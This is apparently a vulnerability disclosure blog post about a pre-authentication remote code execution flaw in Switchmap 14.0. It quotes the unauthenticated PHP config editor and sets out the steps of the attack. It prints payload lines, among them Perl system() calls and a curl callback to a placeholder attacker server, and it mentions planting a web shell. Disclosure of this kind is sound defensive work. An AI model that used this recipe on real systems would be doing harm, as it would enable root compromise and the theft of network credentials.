---
title: "One POST to Own the Network: Unauthenticated RCE in Switchmap 14.0"
excerpt: "An unmaintained Perl network tool, a PHP config editor with no auth, and one HTTP request to shell."
date: "2026-11-27"
category: "cybersecurity"
author: "yup.eng"
image: "/blogBanner/secBanner.png"
---

## The Background

Switchmap is a Perl-based network switch inventory tool that was originally developed at a US research institution. It polls switches over SNMP, reads ARP tables from routers, and generates a set of static HTML pages that tell you which MAC addresses are on which ports. For a network operations centre in the mid-2000s, that was a genuinely useful thing. The last release — version 14.0 — shipped in January 2016, and it has not been touched since.

I came across it while poking around old servers and saw an instance of it lying around. Curious, I pulled the source tarball from SourceForge. The pitch was straightforward: a codebase that talks SNMP to every switch on the network, stores community strings in plaintext, generates HTML from device-supplied data, and ships a PHP web interface. That is a lot of trust in a lot of directions. I started reading.

What I found was a single-request, pre-auth remote code execution bug that gives you shell as the cron user — typically root — on every box still running it.

## The Architecture

Switchmap's design is simple. Three Perl scripts run on cron:

- `ScanSwitch.pl` polls every managed switch via SNMP (hourly)
- `GetArp.pl` reads ARP tables from routers (hourly)
- `SwitchMap.pl` combines the data and generates HTML pages (daily)

An optional bash daemon (`switchmap-daemon`) can trigger these on demand by watching for a file at `/tmp/update-switchmap` every 10 seconds. A CGI script (`FindOffice.pl`) provides a search interface.

All of these scripts share a common configuration module: `ThisSite.pm`. It holds SNMP community strings, SNMPv3 credentials, the list of routers and switches, output directories, and various behavioral flags. Every script loads it via:

```perl
use ThisSite;
```

And then there is `index.php` — a PHP web page that lets you edit `ThisSite.pm` from your browser.

## The Bug

Here is the entire authentication logic in `index.php`:

```php
$configfile='/usr/web/nets/internal/portlists/ThisSite.pm';

if (!isset($_REQUEST['content'])) {
    // render the editor form with current file contents
} else {
    $fh=fopen($configfile, 'w');
    $confdata=stripslashes($_REQUEST['content']);
    fwrite($fh, $confdata);
    fclose($fh);
}
```

There is no authentication. No session. No cookie. No IP check. No CSRF token. If the `content` POST parameter exists, whatever you sent gets written to `ThisSite.pm`. The only processing is `stripslashes()`, which does nothing useful here.

A GET request to `index.php` renders the current `ThisSite.pm` contents in an HTML `<textarea>`. No auth for the read either. So you can read the SNMP community strings for every managed switch, then overwrite the file with whatever you want, all with two unauthenticated HTTP requests.

That alone would be bad — plaintext credential disclosure plus arbitrary config overwrite. But `ThisSite.pm` is not a config file in the way you might think.

## Why Overwriting a Config File Is RCE

In Perl, `use Module;` is semantically equivalent to:

```perl
BEGIN { require "Module.pm"; Module->import(); }
```

The `BEGIN` block causes all top-level code in the module to execute at compile time — before the script's own logic runs. The original `ThisSite.pm` only contains variable assignments and subroutine definitions, so this is normally fine. But there is nothing in the Perl language that restricts what can appear at the top level of a module. If you write `system("id")` between `package ThisSite;` and the closing `1;`, it runs.

So the attack is:

1. POST to `index.php` with a `content` parameter containing a valid `ThisSite.pm` that also includes a `system()` call
2. Wait for the next cron run (up to 60 minutes)
3. The injected code executes as the cron user

That is the entire exploit. One HTTP request. No user interaction. No special configuration. The payload preserves the original config variables, so Switchmap continues to function normally and the compromise is silent.

## Verifying Without Shell Access

The obvious way to confirm this is to write `id > /tmp/proof.txt` and check the file. But what if you are remote with only HTTP access to the target?

**Read your output back through the same door you came in.** The payload appends command output back into `ThisSite.pm` itself:

```perl
system("id >> /usr/web/nets/internal/portlists/ThisSite.pm");
```

After the cron fires, hit `index.php` again with a GET. The `<textarea>` now contains the original config plus the `id` output at the bottom. The same unauthenticated read path that exposed the credentials in the first place now shows you who you are running as.

Other options: an out-of-band callback (`system("curl https://your-server/proof")` and check your access logs), a web shell dropped into the HTML output directory, or — the stealthiest — setting `$WebPageTrailer = '<!-- marker -->';` as a config variable, so every generated Switchmap page contains your marker in an HTML comment after the next full cron cycle. No new files, no outbound connections, and you can verify by reading any page on the site.

## The Bigger Picture

The Switchmap host stores SNMP community strings — and potentially SNMPv3 auth and priv credentials — for every switch it manages. An attacker who lands shell on this box does not just own one server. They own the read (and possibly write) channel to the entire managed network infrastructure. VLAN assignments, port configurations, ARP tables, MAC tables — it is all reachable via SNMP from the compromised host. Switch configurations often contain additional credentials: TACACS+ shared secrets, RADIUS keys, enable passwords.

The scope change from "one Linux box" to "every switch on the network" is what pushes this to CVSS 10.0.

## The Disclosure Problem

The last commit to Switchmap was in 2016. The maintainer's email address — the only contact listed in the source headers — no longer accepts mail. There is no SECURITY.md, no bug tracker, no advisory infrastructure. The SourceForge project page is still up but shows no activity.

This is the uncomfortable part of auditing legacy software. It is not the original author's fault — the tool was written in a different era, with different assumptions about where it would be deployed and who would have network access to it. The maintainer has moved on. The institution may not even know the tool is still running. But somewhere, almost certainly, there is a network operations centre with Switchmap on a server that was set up a decade ago and has been quietly doing its job ever since. That server has `index.php` exposed on the internal network, and probably on a segment that every employee can reach.

I attempted to contact the maintainer directly. The email bounced. I am pursuing alternative contacts through the original institution's channels and have submitted a CVE request through MITRE.

**If you are running Switchmap: delete `index.php` from your deployment. That is the entire mitigation.** If you need a web-based config editor, put HTTP authentication in front of it. But honestly, if you are still running Switchmap in 2026, it may be time to look at what has come along since.

## The Takeaway

Switchmap is not a high-profile target. It is not running on thousands of servers. But the bugs it contains are textbook, and they exist because the tool was written in an era when "it runs on the internal network" was considered sufficient access control. A lot of infrastructure software from that period shares this assumption, and a lot of it is still running.

The uncomfortable truth is that the most dangerous software on your network might not be the thing you patched last Tuesday. It might be the thing nobody has thought about since the person who set it up left the company.

---

*CVE pending assignment via MITRE. If you are affected, the mitigation is to remove `index.php` from your Switchmap deployment.*
